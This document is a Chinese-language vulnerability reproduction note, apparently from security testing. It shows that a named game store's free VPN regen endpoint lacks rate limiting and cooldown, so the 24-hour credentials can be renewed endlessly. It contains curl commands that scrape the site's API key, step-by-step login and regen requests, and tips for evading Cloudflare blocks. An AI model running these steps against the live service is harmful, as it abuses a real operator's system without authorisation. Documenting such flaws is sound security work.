# hsagamestore 免费 VPN `/api/vpnfree/regen` 无频控/无冷却：24h 有效期可无限重置并每次下发全新 ss/vless 凭据

## 适用面 / 原理
自研商城 SPA（`/simg/w2/web2.app.<hash>.js`，FastAPI 风格 `/api/*`）的免费 VPN 模块：`/vpn` 页用 `POST /api/vpnfree/regen` 签发 24 小时期 key，凭据经 `GET /api/vpnfree/status` 的 `me` 块回读（`key` = ss://，`vl_key` = vless://）。
服务端只校验 X-API-Key + Bearer，**不校验“是否已持有效 key”、无冷却、无频率限制、无幂等** ⇒ 已认证账号可在 key 仍有效期内反复调用，每次轮换全部凭据并把 `expires_at` 重置为 `last_claim + 86400`。

## 前置条件
1. 一个已注册且未封禁的自控账号：`POST /api/app/login` 取 `access_token`，`GET /api/me/ban` 应回 `{"banned":false}`。
2. 站点前端常量 X-API-Key：从首页引用的 live bundle 现取（随构建轮换，勿抄死值）。
3. **IPv4 直连**：`curl --noproxy '*' -4` + 桌面浏览器 UA（IPv6 出口或走代理会被 Cloudflare 前置 403/50B 或 403/162B）。

## 复现步骤

### 0) 现取 X-API-Key
```bash
BASE=https://<target>
JS=$(curl -sS --noproxy '*' -4 -A "$UA" "$BASE/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
curl -sS --noproxy '*' -4 -A "$UA" "$BASE$JS" -o app.js
K=$(grep -oE '[0-9a-f]{64}' app.js | head -1)
```

### 1) 基线：未持 key 的原始态
```http
POST /api/app/login
Content-Type: application/json

{"email":"<自控账号邮箱>","password":"<自控账号口令>"}
→ 200 {"success":true,"access_token":"eyJ...","user":{"user_id":<uid>,"balance":0}}

GET /api/me/ban          (X-API-Key + Authorization: Bearer)
→ 200 {"banned":false}

GET /api/vpnfree/status  (X-API-Key + Authorization: Bearer)
→ 200  me: {"need_claim":true,"key":"","vl_key":"","disabled":true,"expires_at":0,"expires_in":0,"quota_gb":1}
```

### 2) 第一发 regen：签发双协议凭据
```http
POST /api/vpnfree/regen
X-API-Key: <KEY>
Authorization: Bearer <token>
Content-Type: application/json

{}
→ 200 / 16B / {"success":true}        # 响应体不携带凭据
```
回读：
```http
GET /api/vpnfree/status
→ 200  me: key="ss://<base64>@<vpn-server>:21035/?outline=1#24hr key <日期>"
           vl_key="vless://<uuid>@<vpn-domain>:443?type=ws&encryption=none&security=tls&host=...&path=%2Fws&sni=...&fp=chrome#24hr key <日期>"
           disabled=false, need_claim=false, expires_at=<now+86400>, expires_in≈86390, port=21035
```
`ss://` 的 base64 段可解出明文 `chacha20-ietf-poly1305:<口令>`。

### 3) 决定性一步：key 仍有效时再发一发
距首发 67.4 秒（此时 `expires_in=86390`，key 完全有效）再次：
```http
POST /api/vpnfree/regen  body {}
→ 200 / 16B / {"success":true}        # md5 与首发逐字节相同，看不出任何“已持 key”闸门
```
回读 `GET /api/vpnfree/status`：
```
ss 口令      旧 → 全新
vless UUID   旧 → 全新
port         21035 → 26859（示例，以实测为准）
expires_at   旧 → 新 last_claim + 86400（24h 生命周期重置）
disabled 仍 false, need_claim 仍 false
```

**判据**：若第二次调用返回 429 / 返回同一 key 且 `expires_at` 不变 / 返回“已持有效 key”类拒绝 → 结论不成立。实测两次均为“接受 + 凭据三元组全部轮换 + 有效期重置”，故判定无频控、无冷却、无“已持有效 key”闸门。

## 副作用边界（实测差分）
- `GET /api/user/<uid>`：`balance` / `vpn_balance` 全程恒 0 ⇒ regen 不铸造余额。
- `GET /api/vpnfree/status` 配额字段全程不变：`used_today`、`rem_today`、`limit`、`vl_rem_today`、`quota_gb`、`devices`、`device_limit` 逐字段全等 ⇒ regen **不重置每日流量额度**。
- 故影响面仅限“有效期”可无限续期，不能把每日 1GB 配额刷穿。

## 失败时的常见原因
- **403 / 50B 或 403 / 162B**：出口是 IPv6 或走了代理；改 `--noproxy '*' -4` + 浏览器 UA。
- **401**：Bearer 缺失或过期，重新 `/api/app/login`。
- **X-API-Key 无效**：从旧 bundle 抄的死值；必须每次现取（随构建轮换）。
- **regen 回 200 但“看不到凭据”**：本接口最容易误判的点 —— 写口响应恒为 16 字节 `{"success":true}`，真实交付物**只能**经第二发 `GET /api/vpnfree/status` 的 `me` 块回读。只看写口会把命中误判成“空回显”。
- **未测项**：本账号 `used_today` 恒 0（未向第三方 VPN 出口发流量），因此“regen 是否会把已消耗流量清零 / 每日 1GB 配额能否被刷穿”未判定，属未测项而非阴性。